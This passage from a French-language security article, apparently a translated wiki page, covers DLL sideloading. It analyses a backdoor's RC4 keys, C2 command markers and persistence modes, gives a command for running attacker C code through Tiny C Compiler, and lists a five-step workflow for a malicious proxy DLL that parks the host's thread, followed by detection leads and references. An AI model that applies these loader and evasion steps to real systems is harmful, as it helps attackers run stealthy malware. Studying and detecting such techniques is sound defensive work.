- Utilise un second résolveur qui parcourt le **PEB → InMemoryOrderModuleList**, analyse chaque table d’exportation par blocs de 4 octets avec un mélange de type Murmur, et ne fait appel à `GetProcAddress` qu’en dernier recours si le hachage est introuvable.

Configuration intégrée et C2
- La configuration se trouve dans le fichier `BluetoothService` déposé, à **l’offset 0x30808** (taille **0x980**), et est déchiffrée avec RC4 à l’aide de la clé `qwhvb^435h&*7`, révélant l’URL C2 et l’agent utilisateur.
- Les balises de rappel construisent un profil d’hôte délimité par des points, ajoutent le marqueur `4Q`, puis chiffrent le tout avec RC4 à l’aide de la clé `vAuig34%^325hGV` avant l’appel à `HttpSendRequestA` sur HTTPS. Les réponses sont déchiffrées avec RC4 et aiguillées au moyen d’un commutateur de marqueurs (`4T` shell, `4V` exécution de processus, `4W/4X` écriture de fichier, `4Y` lecture/exfiltration, `4\\` désinstallation, `4` énumération des lecteurs/fichiers et cas de transfert par blocs).
- Le mode d’exécution dépend des arguments de la ligne de commande : aucun argument = installation de la persistance (service/clé Run) pointant vers `-i` ; `-i` relance le programme avec `-k` ; `-k` ignore l’installation et exécute la charge utile.

Autre chargeur observé
- La même intrusion a déposé Tiny C Compiler et exécuté `svchost.exe -nostdlib -run conf.c` depuis `C:\ProgramData\USOShared\`, avec `libtcc.dll` à ses côtés. Le code source C fourni par l’attaquant intégrait du shellcode, qui a été compilé puis exécuté en mémoire, sans écrire de fichier PE sur le disque. Reproduire avec :

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Cette étape de compilation-exécution basée sur TCC a importé `Wininet.dll` à l’exécution et récupéré un shellcode de deuxième étape depuis une URL codée en dur, offrant ainsi un chargeur flexible qui se fait passer pour une compilation.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Chargement latéral par un hôte signé avec proxy d’exportations et mise en attente d’un thread de l’hôte

Certaines chaînes de chargement latéral de DLL ajoutent des **mécanismes de stabilité** pour que l’hôte légitime reste actif assez longtemps afin de charger proprement les étapes suivantes, au lieu de planter après le chargement de la DLL malveillante.<sup>[[11]](#references)</sup>

Schéma observé
- Déposer un EXE de confiance à côté d’une DLL malveillante portant le nom de dépendance attendu, par exemple `version.dll`.
- La DLL malveillante **redirige toutes les exportations attendues** vers la véritable DLL système (par exemple `%SystemRoot%\\System32\\version.dll`), de sorte que la résolution des importations réussisse et que le processus hôte continue de fonctionner.
- Après son chargement, la DLL malveillante **modifie le point d’entrée de l’hôte** afin que le thread principal boucle indéfiniment dans `Sleep` au lieu de se terminer ou d’exécuter des chemins de code qui mettraient fin au processus.
- Un nouveau thread effectue les opérations malveillantes : il déchiffre le nom ou le chemin de la DLL de l’étape suivante (RC4/XOR sont courants), puis la lance avec `LoadLibrary`.

Pourquoi c’est important
- Le proxy de DLL classique préserve la compatibilité des API, mais ne garantit pas que l’hôte reste actif assez longtemps pour les étapes suivantes.
- Placer le thread principal en attente dans `Sleep(INFINITE)` est un moyen simple de maintenir le processus signé en mémoire pendant que le chargeur effectue le déchiffrement, la préparation ou l’amorçage réseau dans un thread de travail.
- La recherche d’un `DllMain` suspect uniquement ne permet pas de repérer ce schéma si le comportement intéressant se produit après la modification du point d’entrée de l’hôte et le démarrage d’un thread secondaire.

Flux de travail minimal
1. Copiez l’EXE hôte signé et déterminez quelle DLL il résout depuis le répertoire local.
2. Créez une DLL proxy exportant les mêmes fonctions et les redirigeant vers la DLL légitime.
3. Dans `DllMain(DLL_PROCESS_ATTACH)`, créez un thread de travail.
4. Depuis ce thread, modifiez le point d’entrée de l’hôte ou la routine de démarrage du thread principal afin qu’il boucle sur `Sleep`.
5. Déchiffrez le nom/la configuration de la DLL de l’étape suivante et appelez `LoadLibrary` ou mappez manuellement la charge utile.

Pistes défensives
- Des processus signés qui chargent `version.dll` ou des bibliothèques courantes similaires depuis leur propre répertoire d’application plutôt que depuis `System32`.
- Modifications en mémoire au point d’entrée du processus peu après le chargement de l’image, en particulier des sauts/appels redirigés vers `Sleep`/`SleepEx`.
- Des threads créés par une DLL proxy qui appellent immédiatement `LoadLibrary` sur une deuxième DLL dont le nom a été déchiffré.
- Des DLL proxy exportant toutes les fonctions, placées à côté d’exécutables de fournisseurs dans des répertoires de préparation accessibles en écriture, tels que `ProgramData`, `%TEMP%` ou des chemins d’archives décompressées.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Red Canary – Analyses de renseignement : janvier 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Élévation de privilèges à l’aide de TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - Assistant TPQM UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT : détournement de DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Détournement de DLL sous Windows. Exemple simple en C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore déploie un nouveau logiciel malveillant ciblant l’Europe](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility : quand le détournement de DLL rencontre les assistants Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Moniteur de processus Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Doppelgängers numériques : anatomie de campagnes d’usurpation en évolution distribuant Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Convergence des intérêts : analyse des groupes de menaces ciblant un gouvernement d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Au cœur d’Ink Dragon : révélation du réseau relais et du fonctionnement interne d’une opération offensive furtive](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La porte dérobée Chrysalis : analyse approfondie de la boîte à outils de Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno : chaîne ZipSlip → détournement de DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Suivi des campagnes d’espionnage de 2026 du groupe APT iranien Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – élément `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – élément `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – élément `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – élément `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – élément `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – élément `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Rapides et furieux : opérations de Nimbus Manticore pendant le conflit iranien](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Actions de tâche](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 cible des gouvernements et des infrastructures critiques d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Reconstitution et détection du détournement de l’ordre de recherche des DLL sous Windows avec Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Création de bibliothèques natives avec Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Exports natifs avec Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Ordre de recherche des bibliothèques de liens dynamiques](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Format PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Découverte d’une variante de SectopRAT intégrée à un logiciel légitime](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Voler le LIGHTSHOW (première partie)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Opération FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Framework de chargement .NET NetamLoader basé sur XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks détourne le mécanisme de promotion de la marque de la méthode de saisie Sogou](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unité 42 – QUIC et Covert : de nouveaux RAT basés sur HTTP/3 ciblent les gouvernements d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
